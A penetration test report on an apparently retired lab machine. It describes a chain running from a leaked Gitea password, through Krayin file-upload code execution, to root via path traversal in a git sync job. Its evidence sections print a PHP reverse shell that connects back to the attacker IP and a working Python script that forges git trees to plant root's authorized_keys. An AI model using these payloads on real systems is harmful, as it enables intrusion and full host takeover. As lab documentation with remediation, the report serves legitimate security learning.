# Nexus Penetration Test Report

## 1. Executive Summary

On 29 December 2026 a penetration test was carried out against the server at 10.129.42.89, which hosts a public website and two related internal web services.

The tester found that the company's source-code server could be read by anyone who could reach it, and that its saved history still contained a database password. The same password had been reused for the billing system, so the tester was able to sign in there as a member of staff. A flaw in the way the billing system handled uploaded email attachments let the tester place a program on the server and have it run. From that point the tester found a second password in a configuration file, which was also the password of an ordinary user account on the server. A maintenance routine that runs with full administrator rights then let the tester plant a login key for the most privileged account. Both the standard and administrator-only proof files were read.

Overall risk is Critical. Three issues should be addressed before anything else: the leaked password must be purged from the source-code history and rotated, and passwords must not be reused between the billing system and other parts of the platform; the billing system's attachment handling must be fixed so uploaded files can never be run; and the maintenance routine must be prevented from writing outside its own working folder. Passwords kept in configuration files should be moved into a dedicated secrets store and rotated.

## 2. Scope and Methodology

- Target: 10.129.42.89
- Hosted virtual hosts in scope: nexus.htb, git.nexus.htb, billing.nexus.htb
- Attacker host: 10.10.14.129
- Test date: 29 December 2026
- Platform: Linux host; entry point was HTTP (80/tcp) with SSH (22/tcp) also exposed
- Approach: black-box network and web enumeration (port scan, virtual-host fuzzing), review of exposed source-control repositories, authenticated web application testing, exploitation to a remote shell, credential discovery and lateral movement, and local privilege escalation via a scheduled maintenance job
- All testing was performed against the listed target only; no other systems were in scope
- `[MISSING: engagement authorisation / written scope reference]`

## 3. Findings Summary

| ID | Title | Severity | CVSS | Affected component |
|----|-------|----------|------|--------------------|
| F-01 | Authenticated remote code execution through email attachment upload in Krayin 2.2.0 (CVE-2026-5370) | High | 8.8 | billing.nexus.htb web application (Krayin 2.2.0) |
| F-02 | Path traversal in privileged repository sync permits arbitrary file write as root | High | 7.8 | Host 10.129.42.89, scheduled repository sync job (systemd timer) |
| F-03 | Database password exposed in the history of a publicly readable Gitea repository | High | 7.5 | git.nexus.htb (Gitea), project commit history |
| F-04 | Plaintext database password reused as an operating system credential | Medium | 6.5 | `~/var/www/krayin/.env` and jones SSH account |

## 4. Attack Chain

1. Port scan of 10.129.42.89 found 22/tcp (ssh) and 80/tcp (http) open. No finding.
2. `nexus.htb` was mapped to the target in the local hosts file and virtual-host fuzzing of http://nexus.htb/ found two additional hosts: `git.nexus.htb` (200) and `billing.nexus.htb` (302). No finding.
3. The Gitea instance at git.nexus.htb exposed an existing project without authentication (F-03).
4. The commit history of that project contained a `.env` file disclosing `DB_DATABASE`, `DB_USERNAME` and `DB_PASSWORD` (F-03).
5. The hiring manager's email address from the public website, together with that database password (reused as the application password), allowed sign-in to billing.nexus.htb (F-03).
6. The billing application was identified as Krayin 2.2.0, vulnerable to CVE-2026-5370. A PHP reverse shell was uploaded through the email attachment feature and observed in Burp Suite at http://billing.nexus.htb/storage/emails/1/php-reverse-shell.php (F-01).
7. A listener was started and the uploaded file was requested; the reverse shell connected. The session was upgraded to an interactive bash shell (F-01).
8. From the shell, `~/var/www/krayin/.env` was readable and contained a different `DB_PASSWORD`; a `/home/jones` directory was present (F-04).
9. The second database password was accepted for SSH login as jones@10.129.42.89, and the user flag was read (F-04).
10. `systemctl list-timers` showed a repository sync job running every 2 minutes; the sync script built its destination with `os.path.join(stage_path, filepath)` and created parent directories with `os.makedirs(os.path.dirname(target), exist_ok=True)` (F-02).
11. The repository was cloned into a new Gitea repository, a new SSH key was generated in `/tmp`, and a crafted Python payload was transferred to the target and executed to forge a Git tree containing `..` entries that resolved to `/root/.ssh/authorized_keys`. The forged commit was pushed to `main` (F-02).
12. The sync job processed the pushed commit; a new directory containing the attacker's SSH key appeared in Gitea. The key was used to log in as root and read the root flag (F-02).

## 5. Findings

### F-01: Authenticated remote code execution through email attachment upload in Krayin 2.2.0 (CVE-2026-5370)

- Severity: High, CVSS 3.1 8.8 (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H)
- Affected component: billing.nexus.htb web application, Krayin 2.2.0 (email attachment handling)
- Description: The billing application is running Krayin 2.2.0, which the notes record as affected by CVE-2026-5370. The tester confirmed that the issue allows remote code execution: a PHP file uploaded as an email attachment was written under `storage/emails/1/` in the web root, and requesting it caused the web server to execute the file. The upload was performed as an authenticated user (the session was obtained using the hiring manager's account and the password disclosed under F-03).
- Evidence:

  The uploaded file was observed in Burp Suite at the following destination:

  ```
  Saved Destination : http://billing.nexus.htb/storage/emails/1/php-reverse-shell.php
  ```

  Payload uploaded (excerpt of the php-reverse-shell script; the remaining file is the standard pentestmonkey reverse shell boilerplate):

  ```
  set_time_limit (0);
  $VERSION = "1.0";
  $ip = '10.10.15.117';  // CHANGE THIS
  $port = 4455;       // CHANGE THIS
  $chunk_size = 1400;
  ...
  $shell = 'uname -a; w; id; /bin/sh -i';
  ...
  $sock = fsockopen($ip, $port, $errno, $errstr, 30);
  ...
  $process = proc_open($shell, $descriptorspec, $pipes);
  ```

  `[MISSING: the notes give the attacker IP as 10.10.14.129, while the captured payload contains 10.10.15.117; the reason for the difference is not recorded]`

  The listener was started on the attacker host, then the uploaded file was requested in a browser (`http://billing.nexus.htb/storage/emails/1/php-reverse-shell.php`), which returned the reverse shell; the session was upgraded to an interactive bash shell:

  ```
  $ nc -lvnp 4455
  ```

  ```
  $ script -qc /bin/bash /dev/null
  ```

- Impact: An authenticated user of the billing application can execute arbitrary commands on the server as the web server's operating system user. In this engagement that shell was the starting point for reading application configuration, obtaining the OS credentials of a second account, and ultimately reaching root (F-02, F-04).
- Remediation: Upgrade Krayin to a release in which CVE-2026-5370 is fixed, or apply the vendor patch. In addition, do not store email attachments under a path served and executed by the web server (save them outside the web root and serve them through an application handler with a fixed `Content-Disposition: attachment` header), reject or neutralise executable extensions on upload, and disable PHP execution in the `storage` directory at the web server level. Rotate the billing account password that was reused from the database credential.

### F-02: Path traversal in privileged repository sync permits arbitrary file write as root

- Severity: High, CVSS 3.1 7.8 (CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H)
- Affected component: Scheduled repository sync job on 10.129.42.89 (systemd timer executing every 2 minutes)
- Description: The host runs a recurring sync job that copies the contents of a Git repository into a staging directory. The job builds the destination path with `os.path.join(stage_path, filepath)` and creates missing parent directories with `os.makedirs(os.path.dirname(target), exist_ok=True)`, without constraining the resulting path to `stage_path`. A crafted Git repository containing tree entries named `..` therefore causes files to be written outside the staging directory. The tester generated an SSH key pair on the target, forged Git object, tree and commit data that place an `authorized_keys` file along a chain of `..` entries leading to `/root/.ssh`, pushed the result to `main`, and the sync job (which ran with sufficient privilege to write into `/root`) installed the attacker's key. The same mechanism allows overwriting any file writable by that process.
- Evidence:

  The scheduled job was identified with:

  ```
  $ systemctl list-timers
  ```

  which showed a sync triggered every 2 minutes. The vulnerable path handling in the sync script:

  ```
  target = os.path.join(stage_path, filepath)
  os.makedirs(os.path.dirname(target), exist_ok=True)
  ```

  A new SSH key pair was created on the target:

  ```
  $ ssh-keygen -t ed25519 -f /tmp/.k -N ''
  ```

  The repository was cloned into a new Gitea repository, and the following payload was transferred to the target (from the tester's machine via `python -m http.server` and `wget`) and executed inside the repository:

  ```
  #!/usr/bin/env python3
  import hashlib,zlib,os,subprocess,sys,time

  def write_obj(data,t):
      h=("%s %d"%(t,len(data))).encode()+b"\x00"
      s=h+data
      sha=hashlib.sha1(s).hexdigest()
      d=os.path.join(".git","objects",sha[:2])
      os.makedirs(d,exist_ok=True)
      p=os.path.join(d,sha[2:])
      if not os.path.exists(p):
          open(p,"wb").write(zlib.compress(s))
      return sha

  def entry(mode,name,sha):
      return("%s %s"%(mode,name)).encode()+b"\x00"+bytes.fromhex(sha)

  if not os.path.isdir(".git"):
      print("Run inside git repo");sys.exit(1)

  r=subprocess.run(["cat","/tmp/mykey.pub"],capture_output=True,text=True)
  if r.returncode!=0:
      print("ssh-keygen -f /tmp/mykey -N ''");sys.exit(1)
  key=r.stdout.strip()+"\n"

  blob=write_obj(key.encode(),"blob")
  readme=write_obj(b"# Template\n","blob")
  ssh_t=write_obj(entry("100644","authorized_keys",blob),"tree")
  cur=write_obj(entry("40000",".ssh",ssh_t),"tree")
  fir=write_obj(entry("40000","root",cur),"tree")
  for i in range(4):
      fir=write_obj(entry("40000","..",fir),"tree")
  root=write_obj(entry("100644","README.md",readme)+entry("40000","..",fir),"tree")
  ts=int(time.time())
  c="tree %s\nauthor x <x@x> %d +0000\ncommitter x <x@x> %d +0000\n\ninit\n"%(root,ts,ts)
  sha=write_obj(c.encode(),"commit")
  os.makedirs(os.path.join(".git","refs","heads"),exist_ok=True)
  open(os.path.join(".git","refs","heads","main"),"w").write(sha+"\n")
  print("Done: "+sha)
  ```

  `[MISSING: the notes show the key generated at /tmp/.k, while the payload reads /tmp/mykey.pub; the notes do not record how the first key relates to the second path]`

  The forged commit was pushed to `main`. After the sync ran, a new directory containing an SSH key appeared on the Gitea page. Root access was then obtained and the root flag read:

  ```
  $ ssh root@nexus.htb
  ```

  ```
  $ cat root.txt
  [REDACTED]
  ```

- Impact: Any user able to write to the repository consumed by the sync job can write arbitrary files as root on the host, which leads to full system compromise (root login via `authorized_keys`, or overwriting of any configuration, binary or scheduled-task file). Root was obtained and the root proof file read.
- Remediation: Canonicalise each destination path and reject any entry whose resolved location is not inside `stage_path` (for example, reject `..` path components, absolute names, and symlinks, and verify with `realpath`/`commonpath`); stop creating directories from repository-controlled names. Run the sync as a dedicated unprivileged service account whose only writable location is the staging directory, and do not let it write to paths owned by root or by system accounts. Restrict who can push to repositories that feed the sync (the job should not process repositories that ordinary users can modify), and alert on abnormal repository contents such as `..` entries.

### F-03: Database password exposed in the history of a publicly readable Gitea repository

- Severity: High, CVSS 3.1 7.5 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)
- Affected component: git.nexus.htb (Gitea instance), project commit history
- Description: A Gitea instance was reachable on the target at git.nexus.htb and hosted an existing project. No authentication was required to view the project, and its commit history still contained a `.env` file with the application's database name, database user and database password. The file visible at the tip of the repository had been cleaned of important values, but the secret remained retrievable from an earlier commit. The exposed password was also reused as the sign-in password for the billing application, where the tester combined it with the hiring manager's email address published on the public website to log in to billing.nexus.htb.
- Evidence:

  Hostnames were added locally and virtual hosts enumerated:

  ```
  $ echo 10.129.42.89 nexus.htb | sudo tee -a /etc/hosts
  ```

  ```
  $ ffuf -w ~/Downloads/wordlist/bitquark-subdomains-top100000.txt:FFUZ -u http://nexus.htb/ -H "Host: FFUZ.nexus.htb" -fw 4
  ...

          git      [Status: 200, Size: 14472, Words: 1195, Lines: 242, Duration: 28ms]
          billing  [Status: 302, Size: 390, Words: 60, Lines: 12, Duration: 1159ms]
  ```

  `[MISSING: the name of the exposed Gitea project/repository]`

  Commit history of the project contained a `.env` file with:

  ```
  DB_DATABASE=krayin
  DB_USERNAME=krayin
  DB_PASSWORD=[REDACTED]
  ```

  `[MISSING: the hiring manager's email address published on the website is only shown in the screenshot /home/ChromeHearts/nexus.png, not in the notes text]`

  The combination of that email address and the password above was accepted by the billing application at billing.nexus.htb.

- Impact: An unauthenticated visitor to git.nexus.htb obtains database credentials for the Krayin application. Because the same password was reused for an application account, the disclosure also provided direct authentication to the billing application as a staff member, exposing billing data and leading to the code-execution finding F-01.
- Remediation: Remove the secret from the repository and from all history (rewrite history or, at minimum, treat every value ever committed as compromised), rotate the database password and the reused application password, and add configuration files such as `.env` to `.gitignore`. Require authentication for all Gitea repositories and restrict network access to git.nexus.htb; enable Gitea secret scanning/push protection so credentials cannot be committed again. Never reuse one password across the database and an application account.

### F-04: Plaintext database password reused as an operating system credential

- Severity: Medium, CVSS 3.1 6.5 (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N)
- Affected component: `~/var/www/krayin/.env` on 10.129.42.89; jones SSH account
- Description: From the web shell (F-01), the tester could read the file `~/var/www/krayin/.env`, which contained a second `DB_PASSWORD` different from the one exposed in the Gitea history. The host also has a local account `jones` (`/home/jones`). The same database password was accepted for SSH login as jones@10.129.42.89, granting shell access as that user and access to the user flag.
- Evidence:

  From the shell, `~/var/www/krayin/.env` was readable and contained:

  ```
  DB_PASSWORD=[REDACTED]
  ```

  A `/home/jones` directory was present on the host. The same password was used to authenticate over SSH:

  ```
  $ ssh jones@10.129.42.89
  ```

  The user flag in jones's home directory was read; its value is `[REDACTED]`. `[MISSING: exact command used to read the user flag]`

- Impact: Anyone who obtains read access to the application's configuration (for example through the web shell) obtains the operating system credentials of an ordinary user account, enabling interactive SSH access and a stable foothold. This account was then used to enumerate the host and reach the root escalation in F-02.
- Remediation: Rotate the database password and the jones account password immediately, and change both to distinct, randomly generated values. Move secrets out of `.env` into a secret manager or tightly permissioned file owned by the service account and readable only by it, so that an application-user shell cannot read them. Do not reuse service passwords as operating system account passwords. Where feasible, disable SSH password authentication for local accounts in favour of keys (with per-user keys), and review local accounts for unnecessary presence on the host.

## 6. Appendix

### Open ports and services

From the initial scan:

```
$ nmap 10.129.42.89
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-20 14:48 +0700
Nmap scan report for 10.129.42.89
Host is up (0.015s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 3.18 seconds
```

| Port | State | Service | Notes |
|------|-------|---------|-------|
| 22/tcp | open | ssh | Password authentication in use for jones; root login subsequently obtained by key |
| 80/tcp | open | http | Virtual hosts nexus.htb, git.nexus.htb (Gitea), billing.nexus.htb (Krayin 2.2.0) |

Note: the notes give the test date as 29 December 2026, while the captured nmap header reads 2026-09-20 14:48 +0700. `[MISSING: reconciliation of the scan timestamp with the stated test date]`

### Tools used

- nmap
- ffuf (bitquark-subdomains-top100000.txt wordlist)
- Burp Suite
- netcat (nc)
- script
- ssh, ssh-keygen
- wget
- python3 (http.server, and the Git object forging payload)
- systemctl

### Hosts file and test-side changes

```
$ echo 10.129.42.89 nexus.htb | sudo tee -a /etc/hosts
```

### Cleanup performed

`[MISSING: cleanup actions performed (for example removal of the uploaded shell, reverse of the /etc/hosts entry, and removal of the created Gitea repository and SSH keys) are not recorded in the notes]`

### Evidence files

- /home/ChromeHearts/nexus.png (website screenshot; hiring manager's email visible)
- /home/ChromeHearts/gitea.png (Gitea screenshot)

### Other observations

- The notes record CVE-2026-5370 against Krayin 2.2.0 and list it under other observations.
- The public website exposes a hiring manager's email address, which was used together with a reused password to authenticate to the billing application (F-03). While not a vulnerability on its own, publishing staff email addresses lowered the effort required once the password leaked.
- The tester's notes record the box as retired, with OS Linux.
